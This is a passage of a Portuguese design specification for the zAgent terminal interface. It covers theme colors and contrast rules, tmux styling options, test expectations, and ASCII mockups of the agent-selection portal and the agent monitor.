| 2 (256) | Índice da coluna 256 | pinta o índice de `bg` | pinta o índice de `surface` | pinta o índice de `selection` |
| 1 (16 cores) | Coluna 16 cores | não pinta (fundo do terminal) | inverso (SGR 7) | negrito (SGR 1) e o `❯` |
| 0 (sem cor) | Coluna "Sem cor" | não pinta | inverso | negrito e o `❯` |

No nível 0 só existem negrito (1), sublinhado (4) e inverso (7). O sublinhado marca o valor do campo que está sendo editado. `dim` (2) nunca carrega informação: o C já o descarta no nível 0, e ele também não deve ser o único sinal de nada nos outros níveis.

Por que a seleção não usa inverso nos níveis 0 e 1: as barras já usam inverso. Se a seleção também usasse, a linha escolhida pareceria uma barra. O `❯` aparece em todos os níveis, então a seleção nunca depende só do estilo.

Dentro do tmux, o `TERM` é `tmux-256color` e o `COLORTERM` do terminal de fora costuma não chegar aos painéis, então a detecção dá 2 mesmo num terminal de 24 bits. Ao criar a sessão, o launcher passa `-e COLORTERM=truecolor` ao `tmux new-session` quando o terminal de fora tinha `COLORTERM=truecolor` ou `24bit`, e liga `set -as terminal-features ',<TERM de fora>:RGB'`. Sem isso, tudo funciona em 256 cores, que a tabela já cobre.

### 2.6 Regras de pintura

- O monitor e o portal pintam `bg` em todas as células. Depois de todo reset (`ESC[0m`), o código reaplica o estilo base (`fg` sobre `bg`). Para limpar o fim da linha, usa `ESC[K` com o `bg` ativo.
- O monitor desliga a quebra automática de linha (`ESC[?7l`) ao entrar e religa (`ESC[?7h`) ao sair, inclusive no `Ctrl+C` e em erro.
- O zAgent não pinta o painel do agente principal nem o painel de shell. Eles são do Claude Code, do OpenCode e do shell.
- Redesenho por diferença: só as linhas que mudaram são reescritas, no máximo 10 vezes por segundo. Se o terminal responder ao modo sincronizado (DEC 2026), cada quadro vai entre `ESC[?2026h` e `ESC[?2026l`.
- O cursor fica escondido (`ESC[?25l`), mas é posicionado no começo da linha escolhida. Assim, leitor de tela e lupa acompanham a seleção. Num campo de texto, o cursor aparece no ponto de edição.
- O monitor não tem animação. O único movimento é o relógio dos cards e a contagem regressiva das aprovações, atualizados uma vez por segundo.

### 2.7 Cores no tmux

O hub aplica estas opções ao criar a sessão e de novo quando o tema muda. Os valores vêm de `tmuxColors(tema, nível)`: `#rrggbb` no nível 3, `colourN` da coluna 256 no nível 2, o nome ANSI no nível 1 e `default` no nível 0. Abaixo, `<papel>` é esse valor.

| Opção do tmux | Níveis 3 e 2 | Nível 1 | Nível 0 |
|---|---|---|---|
| `status-style` | `bg=<surface>,fg=<muted>` | `bg=default,fg=default` | `bg=default,fg=default` |
| `status-left` | ` #[fg=<accent>,bold]zAgent#[default] ` no layout largo; ` #[fg=<accent>,bold]z#[default] ` no estreito | igual | ` #[bold]zAgent#[default] ` (ou `z`) |
| `window-status-format` | ver abaixo | igual | igual |
| `window-status-current-style` | `fg=<fg>,bg=<selection>,bold` | `reverse,bold` | `reverse,bold` |
| `window-status-bell-style` | `fg=<bg>,bg=<warn>,bold` | `fg=brightyellow,bold,underscore` | `bold,underscore` |
| `pane-border-style` | `fg=<border>` | `fg=brightblack` | `default` |
| `pane-active-border-style` | `fg=<accent>` | `fg=<accent da coluna 16>` | `bold` |
| `message-style` | `bg=<surface>,fg=<fg>` | `reverse` | `reverse` |
| `mode-style` | `bg=<selection>,fg=<fg>` | `reverse` | `reverse` |

Formato das abas (nos dois layouts):

```text
window-status-format          " #{@ztab}#{?@zrun, ▸#{@zrun},}#{?@zpend, #[fg=<warn>]!#{@zpend}#[fg=default],} "
window-status-current-format  igual ao de cima
pane-border-status            top
pane-border-format            "#{?pane_active,#[fg=<accent>#,bold],#[fg=<muted>]} #{@zlabel} #[default]"
```

No nível 0, `#[fg=<warn>]` vira `#[bold]` e `#[fg=default]` vira `#[nobold]`.

Opções do zAgent nas janelas e painéis:

| Opção | Onde | Valor |
|---|---|---|
| `@ztab` | janela | Rótulo da aba, com até 8 colunas. O hub calcula e corta com `…`, porque o tmux mostra o marcador de corte de `#{=/7/…:}` como `_`. |
| `@zrun` | janela | Agentes rodando no projeto da aba. Sempre definido: `"0"` quando não há nenhum, porque `#{?@zrun,…}` é falso para `"0"`, vazio e indefinido. |
| `@zpend` | janela | Aprovações pendentes do projeto da aba. Sempre definido, `"0"` quando não há. |
| `@zlabel` | painel | Título do painel na borda: `Claude Code · zagent`, `Terminal`, `Agentes`. O `cli-real.sh` acha o monitor por ele, então o nome continua. |

O rótulo da aba é `@ztab`, opção de janela, e não `@zlabel`. No contexto da janela, uma opção de painel com o mesmo nome vence a de janela: com `@zlabel` na janela e no painel, `#{@zlabel}` mostra o valor do painel. Isso foi conferido no tmux 3.4.

O `status-right` é texto pronto, que o hub grava direto com `set -g status-right` a cada mudança (seção 6.3). O hub troca `#` por `##` nos nomes de projeto antes de gravar.

### 2.8 O que muda no código do C (fase 2)

1. **Papel novo `surface`** em `ROLES`, logo depois de `bg`. Total: 21 papéis. `styles()` e `tmuxColors()` passam a cobrir `surface`.
2. **Valores do tema Portal.** Mudam só os papéis que não passam no contraste:

   | Papel | Hoje | Novo | Motivo |
   |---|---|---|---|
   | `surface` | não existe | `#14142A` [20,20,42] | papel novo |
   | `selection` | `#5F5FAF` [95,95,175] | `#262648` [38,38,72] | `fg` sobre `#5F5FAF` dá 4,01:1 |
   | `muted` | `#808080` [128,128,128] | `#949494` [148,148,148] | 3,66:1 sobre `selection` |
   | `accent` | `#8A3FFC` [138,63,252] | `#B08CFF` [176,140,255] | 4,09:1 sobre `bg` (o roxo de hoje vai para `art.main`) |
   | `accent2` | `#286EFF` [40,110,255] | `#6EB4FF` [110,180,255] | 3,28:1 sobre `selection` (o azul de hoje vai para `art.bright`) |
   | `border` | `#1E46AA` [30,70,170] | `#6A6A90` [106,106,144] | 2,45:1 sobre `bg`, abaixo de 3:1 |
   | `catastrophic` | `#FF005F` [255,0,95] | `#FF5F87` [255,95,135] | 3,73:1 sobre `selection` |
   | `queued`, `waiting` | `#6C6C6C` [108,108,108] | `#949494` [148,148,148] | 3,89:1 sobre `bg` |
   | `preparing` | `#6EB4FF` [110,180,255] | `#87D7FF` [135,215,255] | mesmo índice 256 de `running` |

   Ficam como estão: `bg`, `fg`, `ok`, `error`, `warn`, `danger`, `running`, `interrupted`, `skipped`, `stopped`, `done`.
3. **Temas.** Sai `mono`. Entram `aurora`, `nebulosa`, `grafite` e `alto-contraste` com os valores da seção 2.3. Cada tema ganha `nome` (o nome de exibição da seção 2.2) e `art` (a paleta da seção 2.4).
4. **Nível 2 com tabela explícita.** Cada tema guarda o índice 256 de cada papel (coluna 256 da seção 2.3), e o código usa esse índice em vez de `rgbTo256`. Motivo: a conversão automática não garante contraste e pode juntar dois estados no mesmo índice. Exemplos: `rgbTo256` leva o `error` do Aurora (`#FF7373`) a 203, e a tabela usa 210, que passa sobre o `selection` em 256; no Aurora original, `running` e `preparing` caíam ambos em 117, por isso os dois foram reajustados. No Portal, a tabela coincide com a conversão automática em todos os papéis de texto.
5. **Nível 1 com tabela explícita.** Cada papel usa a cor da coluna 16 (uma tabela comum mais `accent`, `accent2` e `interrupted` por tema, e `border` no Alto contraste), não `rgbTo16`. `bg`, `surface` e `selection` não pintam fundo. `surface` vira inverso e `selection` vira negrito.
6. **Nível 0.** `selection` vira negrito, não inverso. `surface` vira inverso. Negrito também em `accent`, `warn`, `interrupted`, `error` e `danger`. `catastrophic` continua negrito e inverso.
7. **Testes** (`test/unit/theme.test.ts`):
   - o teste "portal reproduz as cores de hoje" passa a fixar os índices novos: `surface` 233, `selection` 235, `muted` 246, `accent` 141, `accent2` 75, `border` 60, `catastrophic` 204, `queued` e `waiting` 246, `preparing` 117; os outros índices fixados continuam;
   - todo papel de texto deve ter 4,5:1 ou mais sobre `bg`, `surface` e `selection`, em 24 bits e no índice 256 da tabela, em todos os temas; hoje o teste exige 4,5 só para `fg` sobre `bg` e 3 para o resto;
   - `border` deve ter 3:1 ou mais sobre `bg`;
   - selo invertido (`bg` sobre `accent`, `warn`, `danger`, `catastrophic`, `ok`, `error`) deve ter 4,5:1 ou mais;
   - dois papéis de estado diferentes não podem ter o mesmo índice 256 num tema, exceto o grupo cinza (`queued`, `waiting`, `skipped`, `stopped`) e o par `ok` e `done`.
8. **`sanitize`.** A fila de aprovações usa `showInvisible: true`. O texto do card, do quadro e do detalhe usa o modo padrão. O diff usa `keepTab: true`, e a TUI troca cada tab por espaços até a próxima coluna múltipla de 4. Para pintar os marcadores `\u{…}` em inverso, a TUI precisa saber onde eles estão. Pode procurar `\\u\{[0-9A-F]+\}` no texto já limpo: se um agente escrever esse texto de propósito, ele só fica mais visível, nunca menos. Uma saída em pedaços (texto e marcador) também resolve, se o C preferir.

## 3. Portal

O portal é a tela de abertura de `zagent` sem `--agent`. Mantém a arte e a animação de hoje (`src/cli/intro.ts`), com as cores do tema (seção 2.4).

### 3.1 Fluxo

1. A animação de abertura começa. Embaixo aparece a dica `qualquer tecla mostra o menu   q sai`, em `muted`.
2. **Qualquer tecla** durante a animação, inclusive `enter` e `esc`, mostra o menu na hora, sem o deslize de transição. `q` e `Ctrl+C` saem do zAgent.
3. Quando o menu aparece por causa de uma tecla, `enter` fica ignorado por 150 ms. Assim, o mesmo `enter` que pulou a animação (ou um `enter` repetido do teclado) não abre o agente padrão sem querer. As setas funcionam já.
4. Se a animação termina sozinha, o menu aparece com o deslize de hoje, e `enter` funciona assim que o menu fica parado.
5. Com `--agent`, o portal não mostra o menu. Com `ui.intro` desligado, não há animação: o menu aparece direto.

*Animação (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
|+                                   ✦                       |
|                   ···········                              |
|               ·······:::░░▒▒▓▓▓▓▓▒▒░:··        ·      ✦    |
|             ·+··:::░▒█████▓▓▓▓▒▒▒▓▓██▓▒░:····              |
|           ····::░▓█▓▓▓▓▓▓▓▓▓▓▓▓▓▓▒▒░░░▒▓▓▒░·····           |
|          ···::▒▓█▓░░░░░░░░░░░▒▒▒▓▓▓▒░░::░▒▓▒░:····         |
|         ···:░▒█▓▒:::··········:░░▒▓▓▒▒░::·░▓▓▒::···        |
|        ···:░▓█▒░······:::::······:░▒▓▒░░:··░▒█▓░:···       |
|        ···:▒▓▒:··:::░░▒▒▒▒▒▒▒░░···:░▒▒▒░:···░▓█▓░:···      |
|        ···░▓▒░:::░░▒▒▒▒░:··:::░░:··:▒▒▒░:···:░▓█▒::··      |
|        ··:▒▓▒::░░▒▓▒▒░···:░▒▒▓▒▒░:·:▒▒░:···::░▒█▒::···✦    |
|         ·:▒▓▒:░▒▒▓▒░:···░░▒▓███▓▒:·░▒▒░:···:░▒▓██::··      |
|          :▒█▒░▒▒▓▓▒░···:▒░░▒▒▓▒▒░░▒▒░:····:░▒▓▓█▒:···      |
|  +       ·▒█▓░▒▓▓▓▒:···:▒▒::::░░░░:·····:░░▒▓▓█▓░···       |
|           ░▓█▓▒▓▓▓▒░···:░▒▒░:········::░▒▒▓▓▓▓▓▒:··        |
|           ·░▓█▒▓▓▓▒░:···:░▒▒▒▒▒░░░░░▒▒▒▓▓▓▓▓▓█▓░··         |
|            ·:▒▓▓▓▓▓▒░:····:░░▒▒▒▒▓▓▓▓▓▓▓▒▒▒▓█▒░·           |
|             ··░▓▓█▓▓▒░::····:::░░░░░░░░░░▓█▓▒:             |
|              ···░▓██▓▒▒░:::·····:::::░▒▓█▓░:               |
|               ···::░▒███▓▓▒▒▒▒░░▒▒▒▓▓▓▒░:·                 |
|                 ····:::░▒▒▓▓▓▓▓▒▒░░::···                   |
|                         z A g e n t                        |
|                       ·····+······                         |
|                                                            |
|            qualquer tecla mostra o menu   q sai            |
+------------------------------------------------------------+
```

*Animação (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|+                                   ✦                                                +                        |
|                                            ···········                  ✦                                    |
|               ·                        ·······:::░░▒▒▓▓▓▓▓▒▒░:··                                ✦            |
|              +                       ····:::░▒█████▓▓▓▓▒▒▒▓▓██▓▒░:····                                       |
|                                    ····::░▓█▓▓▓▓▓▓▓▓▓▓▓▓▓▓▒▒░░░▒▓▓▒░·····                         +          |
|                                   ···::▒▓█▓░░░░░░░░░░░▒▒▒▓▓▓▒░░::░▒▓▒░:····                             +    |
|                                  ···:░▒█▓▒:::··········:░░▒▓▓▒▒░::·░▓▓▒::···                                 |
|                                 ···:░▓█▒░······:::::······:░▒▓▒░░:··░▒█▓░:···                                |
|                              +  ···:▒▓▒:··:::░░▒▒▒▒▒▒▒░░···:░▒▒▒░:···░▓█▓░:···  ·       ✦                    |
|                                 ···░▓▒░:::░░▒▒▒▒░:··:::░░:··:▒▒▒░:···:░▓█▒::··                               |
|                      +          ··:▒▓▒::░░▒▓▒▒░···:░▒▒▓▒▒░:·:▒▒░:···::░▒█▒::···                              |
|                                  ·:▒▓▒:░▒▒▓▒░:···░░▒▓███▓▒:·░▒▒░:···:░▒▓██::··                               |
|                                   :▒█▒░▒▒▓▓▒░···:▒░░▒▒▓▒▒░░▒▒░:····:░▒▓▓█▒:···                               |
|  +        ·                     ✦ ·▒█▓░▒▓▓▓▒:···:▒▒::::░░░░:·····:░░▒▓▓█▓░···            ✦                   |
|                                    ░▓█▓▒▓▓▓▒░···:░▒▒░:········::░▒▒▓▓▓▓▓▒:··                                 |
|                                    ·░▓█▒▓▓▓▒░:···:░▒▒▒▒▒░░░░░▒▒▒▓▓▓▓▓▓█▓░··                                  |
|                             ✦✦      ·:▒▓▓▓▓▓▒░:····:░░▒▒▒▒▓▓▓▓▓▓▓▒▒▒▓█▒░·                                    |
|                             +        ··░▓▓█▓▓▒░::····:::░░░░░░░░░░▓█▓▒:        ✦                             |
|               ✦                       ···░▓██▓▒▒░:::·····:::::░▒▓█▓░:                                        |
|                                ✦       ···::░▒███▓▓▒▒▒▒░░▒▒▒▓▓▓▒░:·                                          |
|                                          ····:::░▒▒▓▓▓▓▓▒▒░░::···                                            |
|                                                  z A g e n t                                                 |
|                            +                   ············                    ✦                             |
|                                                                                                              |
|                                     qualquer tecla mostra o menu   q sai                                     |
+--------------------------------------------------------------------------------------------------------------+
```

### 3.2 Menu

- Título: **Qual agente abrir?** (hoje é "Qual modelo escolher?"), em `fg` e negrito.
- Itens, nesta ordem:
  1. os agentes ativos em `agents.enabled`, na ordem Claude Code e OpenCode (na v0.2 só existem esses dois);
  2. uma linha vazia;
  3. **Cor do portal**, com o nome do tema atual à direita;
  4. **Configurações**.
- À direita de cada agente aparece uma etiqueta em `muted`: `padrão` para o `agents.defaultMain`, `não instalado` quando o comando do agente não está no `PATH`.
- O item escolhido começa no agente padrão. Ele tem o `❯` em `accent`, o nome em `accent` e negrito, e a moldura que pulsa entre `art.bright` e `art.main`. Os outros itens ficam em `fg`.
- Teclas: `↑ ↓` (ou `k j`) movem e pulam a linha vazia; `enter` abre; `esc` e `q` saem. Não há atalho por número.
- Abrir um agente grava a escolha em `agents.defaultMain`, como a v0.1 já faz com `saveAgentChoice`. Com `--agent`, nada é gravado. As configurações avisam isso (seção 5.8).
- Se `agents.enabled` estiver vazio no arquivo, o menu mostra os dois agentes.

```text
+-- 60 colunas ----------------------------------------------+
|✦                        ········   +                       |
|                      ···::░░▒▒▒▒░:·                        |
|               ✦     ·:▒█▓▒░::··:░▒█▓░·         ✦      +    |
|              ✦     ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                    |
|                   ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                 |
|                  ·██▓░:···:::··░▒:··░▓▓▓▓··                |
|                  :▓▒░··:░▒░░▒▓▒░▒:·:▒▓▓░█░··   ✦           |
|                  ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··               |
|                 ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··               |
|                 ··:▓▒::▒▓▒░···:░░:::··▒▒:··                |
|                  ··:░▓░░▒▓▓▒░::···::▒█▒:··            ·    |
|                   ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                   |
|                     ····::░▒▒▒▒░:·                         |
|                                                            |
|                     Qual agente abrir?                     |
|                                                            |
|        ❯ Claude Code                         padrão        |
|          OpenCode                                          |
|                                                            |
|          Cor do portal                       Portal        |
|          Configurações                                     |
|                                                            |
|             ↑↓ escolher   enter abrir   q sair             |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|✦                                   +             ········                           ✦                        |
|                                               ···::░░▒▒▒▒░:·            ✦                                    |
|               ✦                              ·:▒█▓▒░::··:░▒█▓░·                                 +            |
|              ✦                              ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                                             |
|                                            ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                               ✦          |
|                                           ·██▓░:···:::··░▒:··░▓▓▓▓··                                    ✦    |
|                                           :▓▒░··:░▒:░▒▓▒░▒:·:▒▓▓░█░··                                        |
|                                           ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··  ✦                                     |
|                              ✦           ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··           ✦       +                    |
|                                          ··:▓▒::▒▓▒░···:░░:::··▒▓:··                                         |
|                      ✦                    ··:░▓░░▒▓▓▒░::···::▒█▒:··                                          |
|                                            ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                                            |
|                                              ····::░▒▒▒▒░:·                                                  |
|                                                                                                              |
|                                              Qual agente abrir?                                              |
|                                                                                                              |
|                                 ❯ Claude Code                         padrão                                 |
|                                   OpenCode                                                                   |
|                                                                                                              |
|                                   Cor do portal                       Portal                                 |
|                                   Configurações                                                              |
|                                                                                                              |
|                                      ↑↓ escolher   enter abrir   q sair                                      |
+--------------------------------------------------------------------------------------------------------------+
```

### 3.3 Agente não instalado

O item continua no menu com a etiqueta `não instalado`. O primeiro `enter` nele não abre nada: mostra o aviso abaixo do menu, em `warn`, com o comando de instalação em `fg`. Um segundo `enter` no mesmo item tenta abrir assim mesmo (o comando pode estar num caminho fora do `PATH` que a CLI aceita). Mover a seleção apaga o aviso.

| Agente | Comando procurado | Instalação mostrada |
|---|---|---|
| Claude Code | `claude` | `npm install -g @anthropic-ai/claude-code` |
| OpenCode | `opencode` | `npm install -g opencode-ai` |

```text
+-- 60 colunas ----------------------------------------------+
|✦                        ········   +                       |
|                      ···::░░▒▒▒▒░:·                        |
|               ✦     ·:▒█▓▒░::··:░▒█▓░·         ✦      +    |
|              ✦     ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                    |
|                   ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                 |
|                  ·██▓░:···:::··░▒:··░▓▓▓▓··                |
|                  :▓▒░··:░▒░░▒▓▒░▒:·:▒▓▓░█░··   ✦           |
|                  ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··               |
|                 ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··               |
|                 ··:▓▒::▒▓▒░···:░░:::··▒▒:··                |
|                  ··:░▓░░▒▓▓▒░::···::▒█▒:··            ·    |
|                   ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                   |
|                     ····::░▒▒▒▒░:·                         |
|                                                            |
|                     Qual agente abrir?                     |
|                                                            |
|          Claude Code                         padrão        |
|        ❯ OpenCode                     não instalado        |
|                                                            |
|          Cor do portal                       Portal        |
|          Configurações                                     |
|                                                            |
|        Não achei o OpenCode. Instale com:                  |
|        npm install -g opencode-ai                          |
|        Enter de novo tenta abrir mesmo assim.              |
|                                                            |
|             ↑↓ escolher   enter abrir   q sair             |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|✦                                   +             ········                           ✦                        |
|                                               ···::░░▒▒▒▒░:·            ✦                                    |
|               ✦                              ·:▒█▓▒░::··:░▒█▓░·                                 +            |
|              ✦                              ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                                             |
|                                            ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                               ✦          |
|                                           ·██▓░:···:::··░▒:··░▓▓▓▓··                                    ✦    |
|                                           :▓▒░··:░▒:░▒▓▒░▒:·:▒▓▓░█░··                                        |
|                                           ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··  ✦                                     |
|                              ✦           ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··           ✦       +                    |
|                                          ··:▓▒::▒▓▒░···:░░:::··▒▓:··                                         |
|                      ✦                    ··:░▓░░▒▓▓▒░::···::▒█▒:··                                          |
|                                            ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                                            |
|                                              ····::░▒▒▒▒░:·                                                  |
|                                                                                                              |
|                                              Qual agente abrir?                                              |
|                                                                                                              |
|                                   Claude Code                         padrão                                 |
|                                 ❯ OpenCode                     não instalado                                 |
|                                                                                                              |
|                                   Cor do portal                       Portal                                 |
|                                   Configurações                                                              |
|                                                                                                              |
|                                 Não achei o OpenCode. Instale com:                                           |
|                                 npm install -g opencode-ai                                                   |
|                                 Enter de novo tenta abrir mesmo assim.                                       |
|                                                                                                              |
|                                      ↑↓ escolher   enter abrir   q sair                                      |
+--------------------------------------------------------------------------------------------------------------+
```

### 3.4 Cor do portal

- A tela lista os cinco temas com a descrição (seção 2.2). O tema atual começa escolhido.
- **Prévia ao vivo:** mover a seleção repinta a tela inteira com o tema escolhido (arte, texto e a caixa "Prévia"). A caixa mostra um cabeçalho do monitor, três cards (rodando, pronto, erro), uma linha de aprovação PERIGOSO e uma barra de abas do tmux. Nada é gravado enquanto você só olha.
- `enter` usa o tema: grava `ui.theme`, o hub reaplica as cores do tmux e todos os monitores abertos repintam na hora. A tela volta ao menu, com o nome novo ao lado de "Cor do portal".
- `esc` volta ao menu e restaura o tema anterior.
- Com 16 cores, a prévia avisa abaixo da caixa: `Neste terminal (16 cores) os temas mudam pouco.` Sem cor: `Sem cor (NO_COLOR): o tema vale quando houver cor.`

```text
+-- 60 colunas ----------------------------------------------+
|                      ···::░░▒▒▒▒░:·                        |
|               ✦     ·:▒█▓▒░::··:░▒█▓░·         ✦      +    |
|              ✦     ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                    |
|                   ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                 |
|                  ·██▓░:···:::··░▒:··░▓▓▓▓··                |
|                  :▓▒░··:░▒░░▒▓▒░▒:·:▒▓▓░█░··   ✦           |
|                  ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··               |
|                 ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··               |
|                 ··:▓▒::▒▓▒░···:░░:::··▒▒:··                |
|                  ··:░▓░░▒▓▓▒░::···::▒█▒:··            ·    |
|                   ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                   |
|                                                            |
|                       Cor do portal                        |
|     Vale para o portal, o monitor e as bordas do tmux.     |
|                                                            |
|          Portal          roxo e azul (padrão)              |
|        ❯ Aurora          verde-água e violeta              |
|          Nebulosa        rosa e lilás                      |
|          Grafite         cinza e ciano, discreto           |
|          Alto contraste  preto, branco e amarelo           |
|                                                            |
|  ┌ Prévia ──────────────────────────────────────────────┐  |
|  │ z  zagent  ▸1 ✗1 ✓1                    ! 1 aprovação │  |
|  │ ▸ api  RODANDO  2:14                                 │  |
|  │ ✓ front  PRONTO  6:40                                │  |
|  │ ✗ docs  ERRO  0:52                                   │  |
|  │ ! PERIGOSO  git push origin zagent/api               │  |
|  │ z  Agentes  zagent ▸1 !1  site                    !1 │  |
|  └──────────────────────────────────────────────────────┘  |
|                                                            |
|              ↑↓ ver   enter usar   esc voltar              |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|✦                                   +             ········                           ✦                        |
|                                               ···::░░▒▒▒▒░:·            ✦                                    |
|               ✦                              ·:▒█▓▒░::··:░▒█▓░·                                 +            |
|              ✦                              ·▒█▒▒▓▓▓▒▒░░:··:░▓█░                                             |
|                                            ·▓▓▓▓▒░░░░░░▒▒░··:▒▓▓▓:·                               ✦          |
|                                           ·██▓░:···:::··░▒:··░▓▓▓▓··                                    ✦    |
|                                           :▓▒░··:░▒:░▒▓▒░▒:·:▒▓▓░█░··                                        |
|                                           ░█░:·:░▒:·░▒▓▒░:·:░▓▒░░▓:··  ✦                                     |
|                              ✦           ··▓▓··:▒▒░·:▒░::░▒▒▒░░:▒▒:··           ✦       +                    |
|                                          ··:▓▒::▒▓▒░···:░░:::··▒▓:··                                         |
|                      ✦                    ··:░▓░░▒▓▓▒░::···::▒█▒:··                                          |
|                                            ··::░▓█▒▒▓▓▓▓▓▒▒▓█▒···                                            |
|                                              ····::░▒▒▒▒░:·                                                  |
|                                                                                                              |
|                                                  ┌ Prévia ──────────────────────────────────────────────┐    |
|    Cor do portal                                 │ z  zagent  ▸1 ✗1 ✓1                    ! 1 aprovação │    |
|    Vale para o portal, o monitor                 │ ▸ api  RODANDO  2:14                                 │    |
|    e as bordas do tmux.                          │ ✓ front  PRONTO  6:40                                │    |
|                                                  │ ✗ docs  ERRO  0:52                                   │    |
|      Portal          roxo e azul (padrão)        │ ! PERIGOSO  git push origin zagent/api               │    |
|    ❯ Aurora          verde-água e violeta        │ z  Agentes  zagent ▸1 !1  site                    !1 │    |
|      Nebulosa        rosa e lilás                └──────────────────────────────────────────────────────┘    |
|      Grafite         cinza e ciano, discreto                                                                 |
|      Alto contraste  preto, branco e amarelo                                                                 |
|                                                                                                              |
|                                       ↑↓ ver   enter usar   esc voltar                                       |
+--------------------------------------------------------------------------------------------------------------+
```

### 3.5 Saída

`esc` ou `q` no menu tocam a animação de saída de hoje, sem mudança. Com `ui.intro` desligado, o zAgent só escreve `zAgent fechado.` e sai.

```text
+-- 60 colunas ----------------------------------------------+
|                                                            |
|                                                            |
|                                                            |
|          ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━          |
|                                                            |
|                                                            |
|                                                            |
|                       até a próxima                        |
|                                                            |
|                                                            |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|                                                                                                              |
|                                                                                                              |
|                                                                                                              |
|                    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━                    |
|                                                                                                              |
|                                                                                                              |
|                                                                                                              |
|                                                até a próxima                                                 |
|                                                                                                              |
|                                                                                                              |
+--------------------------------------------------------------------------------------------------------------+
```

### 3.6 Modo linha (`TERM=dumb`)

Sem arte, sem animação e sem cor. O portal escreve uma lista numerada e lê um número. `enter` sozinho abre o item 1 (o agente padrão). "Configurações" responde `As configurações precisam de um terminal completo. Edite ~/.zagent/settings.json.` e mostra a lista de novo.

```text
+-- 60 colunas ----------------------------------------------+
|$ zagent                                                    |
|zAgent                                                      |
|Qual agente abrir?                                          |
|  1. Claude Code (padrão)                                   |
|  2. OpenCode (não instalado)                               |
|  3. Configurações (precisa de um terminal completo)        |
|Número e enter (enter sozinho = 1, q sai): _                |
+------------------------------------------------------------+
```

### 3.7 Larguras

- A arte segue as regras de tamanho de hoje (os desenhos acima são capturas do `intro.ts` em 60 e 110 colunas).
- O bloco do menu tem 44 colunas e fica centralizado.
- Abaixo de 46 colunas ou 18 linhas, o portal não mostra a arte, só o título e o menu.

## 4. Monitor

### 4.1 Onde o monitor fica

- **Layout largo** (padrão a partir de 110 colunas): uma janela do tmux por projeto. O agente principal fica à esquerda, com 58% da largura. O shell fica embaixo dele, com 32% da altura. O monitor fica à direita e mostra só os agentes daquele projeto. Em 110 colunas, isso dá 63 colunas para o agente e 46 para o monitor.
- **Layout estreito** (celular): uma janela `Trabalho·<projeto>` por projeto (agente em cima, shell embaixo, com 35% da altura) e uma única janela `Agentes`, com o monitor do projeto em foco. `[` e `]` trocam o projeto em foco (seção 5.7).
- O monitor usa **cards compactos** quando o painel tem menos de 72 colunas e **cards largos** com 72 ou mais.
- Abaixo de 40×10, o monitor mostra só `Aumente a janela (mínimo 40×10).`
- As telas cheias (aprovações, diff, juntar, limpeza, configurações, ajuda) ocupam o painel do monitor. Se o painel tiver menos de 80 colunas e a janela tiver mais de um painel, o zAgent dá zoom no painel (`resize-pane -Z`) ao abrir a tela e tira o zoom ao fechar, mas só se foi ele quem deu o zoom.

*Janela inteira do tmux, layout largo (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|── Claude Code ────────────────────────────────────────────────┬── Agentes ───────────────────────────────────|
|                                                               │ z  zagent  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1          ! 2 |
| > Crie dois agentes: api, com a rota de pagamentos, e         │ ↯ 1 interrompido. r retoma.                  |
|   front, com o formulário. Depois me mostre o diff.           │❯ ▸ api  RODANDO  2:51              ! aprovar |
|                                                               │  │   Bash npm run build                      |
|   Criei os agentes api e front no zAgent. Eles rodam em       │  │ pedido git push origin zagent/api         |
|   paralelo; acompanhe no monitor ao lado.                     │  │ ! Esperando você aprovar. Tecle a.        |
|                                                               │  ◔ infra  PREPARANDO  0:04                   |
|   (aqui fica a conversa com o agente principal, na            │  │ Criando o worktree…                       |
|   interface do próprio Claude Code)                           │  ◌ migra  NA FILA                            |
|                                                               │  │ 1º na fila. Até 4 por vez, todas as abas. |
|                                                               │  ◷ testes  ESPERANDO                         |
|                                                               │  │ Espera terminar: api, migra.              |
|                                                               │  ↯ cache  INTERROMPIDO  3:05                 |
|                                                               │  │ Parou quando o zAgent fechou. r retoma.   |
| >                                                             │  ✗ docs  ERRO  0:52                          |
|                                                               │  │ Saiu com código 1: npm ERR! Missing s…    |
|── Terminal ───────────────────────────────────────────────────┤  ✓ front  PRONTO  6:40                       |
| ~/dev/zagent $ git status --short                             │  │ +42 -7 em 3 arquivos             US$ 0,21 |
